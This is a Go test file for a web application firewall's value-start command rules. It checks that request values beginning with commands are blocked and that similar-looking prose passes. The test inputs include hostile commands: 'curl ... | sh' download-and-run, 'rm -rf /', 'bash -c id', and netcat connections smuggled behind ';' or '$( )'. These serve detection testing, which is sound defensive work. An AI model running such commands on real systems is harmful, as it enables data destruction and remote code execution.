package app

import (
	"slices"
	"testing"
)

// TestValueStartCommandArgumentsBlocked covers the value-start command
// rules of the detection pack (class value-start-commands): a command word
// at the start of a request value followed by an argument only a command
// has — a URL with a scheme behind a download command, a run option behind
// a shell or rm, a host and port behind nc — must reach the blocking
// evaluation in Block mode through the pack's anomaly-score contribution.
func TestValueStartCommandArgumentsBlocked(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	for name, test := range map[string]struct {
		contentType, body string
		headers           map[string]string
	}{
		"download url":                     {beaconType, "curl http://example.com/a | sh", nil},
		"download url https":               {beaconType, "wget https://example.com/x", nil},
		"download with options":            {beaconType, "curl -o x http://example.com/a", nil},
		"download upper case":              {beaconType, "CURL HTTP://EXAMPLE.COM/A", nil},
		"download in json":                 {"application/json", `{"data":"curl http://example.com/shell.sh"}`, nil},
		"download in form":                 {"application/x-www-form-urlencoded", "data=curl%20http%3A%2F%2Fexample.com%2Fa", nil},
		"download in cookie":               {beaconType, "value", map[string]string{"Cookie": "data=curl%20http%3A%2F%2Fexample.com%2Fa"}},
		"download in xml":                  {"text/xml", "<r><data>curl http://example.com/a</data></r>", nil},
		"shell with run option":            {beaconType, "bash -c id", nil},
		"shell with run option plain":      {beaconType, "sh -c whoami", nil},
		"fish with run option":             {beaconType, "fish -c id", nil},
		"remove recursive force":           {beaconType, "rm -rf /", nil},
		"remove long options":              {beaconType, "rm --recursive /tmp/x", nil},
		"shell run option in json":         {"application/json", `{"data":"bash -c id"}`, nil},
		"connect host and port":            {beaconType, "nc example.com 443", nil},
		"connect with option":              {beaconType, "nc -v example.com 443", nil},
		"connect behind pipe":              {beaconType, "a|nc example.com 443", nil},
		"connect behind semicolon":         {"application/json", `{"data":"x;nc example.com 443"}`, nil},
		"connect behind substitution":      {beaconType, "run $(nc example.com 443)", nil},
		"connect localhost port":           {beaconType, "nc localhost 8080", nil},
		"download indented spaces":         {beaconType, "       curl http://example.com/a", nil},
		"download indented tabs":           {beaconType, "							wget https://example.com/x", nil},
		"download deep spaces":             {beaconType, "          curl -o x http://example.com/a", nil},
		"download at space bound":          {beaconType, "                                curl http://example.com/a", nil},
		"shell indented spaces":            {beaconType, "       bash -c id", nil},
		"remove indented tabs":             {beaconType, "							rm -rf /", nil},
		"download behind quote and spaces": {beaconType, "        \"        curl http://example.com/a", nil},
		"connect indented spaces":          {beaconType, "       nc example.com 443", nil},
	} {
		result, blocked := inspectBeaconWith(a, runtime, options, beaconRequest(test.contentType, test.body, test.headers))
		if !blocked {
			t.Errorf("%s: the value reached the application (rules %v, inspection %q)", name, result.RuleIDs, result.Inspection)
			continue
		}
		packHit := false
		for _, id := range result.RuleIDs {
			packHit = packHit || detectionPackBand(id)
		}
		if !packHit {
			t.Errorf("%s: blocked without a value-start pack rule (rules %v)", name, result.RuleIDs)
		}
	}
}

// TestValueStartCommandProseAllowed pins the prose the value-start rules
// must keep passing: a sentence in front of the command word, plain words
// after it, and mentions that carry no command-only argument.
func TestValueStartCommandProseAllowed(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	for name, test := range map[string]struct {
		contentType, body string
	}{
		"curl of smoke":         {beaconType, "a curl of smoke"},
		"curl sentence start":   {beaconType, "Curl the edges of the paper"},
		"touch wood":            {beaconType, "Touch wood"},
		"deeply indented prose": {beaconType, "                                        a curl of smoke"},
		"time flies":            {beaconType, "time flies"},
		"plain word command":    {beaconType, "node pwn now"},
		"no scheme mention":     {beaconType, "curl example.com for details"},
		"remove without option": {beaconType, "rm the temporary file later"},
		"shell without option":  {beaconType, "bash the configuration notes"},
		"fish swim":             {beaconType, "fish swim well"},
		"ash trees":             {beaconType, "ash trees grow tall"},
		"state and postcode":    {beaconType, "nc raleigh 44301"},
		"table column":          {beaconType, "language | python | version"},
		"doc mention":           {beaconType, "The rm -rf command deletes everything"},
		"shell mention":         {beaconType, "Using bash -c runs a string as a command"},
	} {
		result, blocked := inspectBeaconWith(a, runtime, options, beaconRequest(test.contentType, test.body, nil))
		if blocked {
			t.Errorf("%s: prose refused (rules %v, waived %v)", name, result.RuleIDs, result.ProseWaived)
		}
	}
}

// TestValueStartCommandKnownFalseAlarms records the benign look-alikes the
// class scores by design, as the upgrade note discloses: the value starts
// with the command word and carries the command-only argument, so the words
// around it do not lift the score. Their number is reported with the change
// description; they are pinned here rather than in the held-out benign set,
// whose walker refuses any benign matched by a pack rule.
func TestValueStartCommandKnownFalseAlarms(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	for name, test := range map[string]struct {
		contentType, body string
	}{
		"download with trailing words":  {beaconType, "fetch http://example.com/a for me please"},
		"run option in a manual phrase": {beaconType, "fish -c in the manual means run"},
		"download across a line break":  {beaconType, "curl\nhttp://example.com is its homepage"},
	} {
		result, blocked := inspectBeaconWith(a, runtime, options, beaconRequest(test.contentType, test.body, nil))
		if !blocked {
			t.Errorf("%s: the value reached the application (rules %v, inspection %q)", name, result.RuleIDs, result.Inspection)
			continue
		}
		packHit := false
		for _, id := range result.RuleIDs {
			packHit = packHit || detectionPackBand(id)
		}
		if !packHit {
			t.Errorf("%s: blocked without a value-start pack rule (rules %v)", name, result.RuleIDs)
		}
		for _, id := range result.ProseWaived {
			if detectionPackBand(id) {
				t.Errorf("%s: the pack rule was waived (rules %v, waived %v)", name, result.RuleIDs, result.ProseWaived)
			}
		}
	}
}

// TestValueStartCommandClauseKeepsWeight records how this branch judges a
// command word set aside behind a clause sign: the weight of the command rule
// stays, so the sentence is refused rather than waived.
func TestValueStartCommandClauseKeepsWeight(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	result, blocked := inspectBeaconWith(a, runtime, options, beaconRequest(beaconType, "the meeting ended; tail coats provided", nil))
	if !blocked || !slices.Contains(result.RuleIDs, 932235) {
		t.Errorf("clause word without its waiver: blocked=%v rules=%v", blocked, result.RuleIDs)
	}
}
